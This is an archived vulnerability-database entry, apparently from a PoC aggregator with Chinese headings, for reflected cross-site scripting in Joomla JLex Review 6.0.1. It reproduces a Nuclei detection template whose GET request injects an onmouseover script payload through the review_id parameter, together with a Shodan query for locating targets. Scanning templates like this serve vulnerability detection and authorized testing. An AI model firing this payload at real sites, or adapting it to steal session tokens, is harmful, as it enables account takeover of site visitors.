---
title: 'joomla-jlex-xss: Joomla JLex Review 6.0.1 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: joomla
product: Joomla JLex
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/joomla-jlex-review-xss.yaml
biupoc_url: https://poc.biu.life/ti/1Kl9Pqpv_H3atN_nY5fJ-DoDhUlIPsc79z2iRdJkqlWaF2VZYcnAGeHK7_gM7akN5TBPrTrEJQp2XjXhGferjJozHPhDEGlDi0F2_T_3kzvUEYR-nQ
references:
- https://nvd.nist.gov/vuln/detail/CVE-2023-54360
- https://www.exploit-db.com/exploits/51645
- https://cvefeed.io/vuln/detail/CVE-2023-54360
- https://www.sentinelone.com/vulnerability-database/cve-2023-54360/
- https://www.vulncheck.com/advisories/joomla-jlex-review-reflected-xss-via-review-id-parameter
- https://privdayz.com/exploits/joomla-jlex-review-6-0-1-reflected-xss/
- https://dbugs.ptsecurity.com/vulnerability/PT-2026-31727
- https://github.com/cisagov/vulnrichment/blob/develop/2023/54xxx/CVE-2023-54360.json
- https://app.opencve.io/cve/CVE-2023-54360
- https://cve.imfht.com/intel/579654?lang=en
---

# joomla-jlex-xss: Joomla JLex Review 6.0.1 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/1Kl9Pqpv_H3atN_nY5fJ-DoDhUlIPsc79z2iRdJkqlWaF2VZYcnAGeHK7_gM7akN5TBPrTrEJQp2XjXhGferjJozHPhDEGlDi0F2_T_3kzvUEYR-nQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Joomla JLex
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The attacker can send to victim a link containing a malicious URL in an email or instant message can perform a wide variety of actions, such as stealing the victim's session token or login credentials.

## PoC

```yaml
id: joomla-jlex-xss

info:
  name: Joomla JLex Review 6.0.1 - Cross-Site Scripting
  author: r3Y3r53
  severity: medium
  description: |
    The attacker can send to victim a link containing a malicious URL in an email or instant message can perform a wide variety of actions, such as stealing the victim's session token or login credentials.
  reference:
    - https://www.exploitalert.com/view-details.html?id=39732
    - https://www.exploit-db.com/exploits/51645
    - https://extensions.joomla.org/extension/jlex-review/
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.favicon.hash:-1950415971
  tags: joomla,xss,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/?review_id=1&itwed%22onmouseover=%22confirm(document.domain)%22style=%22position:absolute%3bwidth:100%25%3bheight:100%25%3btop:0%3bleft:0%3b%22b7yzn=1"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '<a href="/?itwed"onmouseover="confirm(document.domain)"style='
          - 'jlex-review'
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100cfc1ea138f24a93c0e71c831ecbd4cdb4da0bb82987356d46520809187b2f98302210090730cf9af48ae5195c83b10f8cd924a366b9c7a206731a2c0dd49d5e22cefee:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_joomla-jlex-xss-joomla-jlex-review-6-0-1-cross-site-scripting.yaml`](../../pocs/2025/2025_joomla-jlex-xss-joomla-jlex-review-6-0-1-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/joomla-jlex-review-xss.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2023-54360
- https://www.exploit-db.com/exploits/51645
- https://cvefeed.io/vuln/detail/CVE-2023-54360
- https://www.sentinelone.com/vulnerability-database/cve-2023-54360/
- https://www.vulncheck.com/advisories/joomla-jlex-review-reflected-xss-via-review-id-parameter
- https://privdayz.com/exploits/joomla-jlex-review-6-0-1-reflected-xss/
- https://dbugs.ptsecurity.com/vulnerability/PT-2026-31727
- https://github.com/cisagov/vulnrichment/blob/develop/2023/54xxx/CVE-2023-54360.json
- https://app.opencve.io/cve/CVE-2023-54360
- https://cve.imfht.com/intel/579654?lang=en
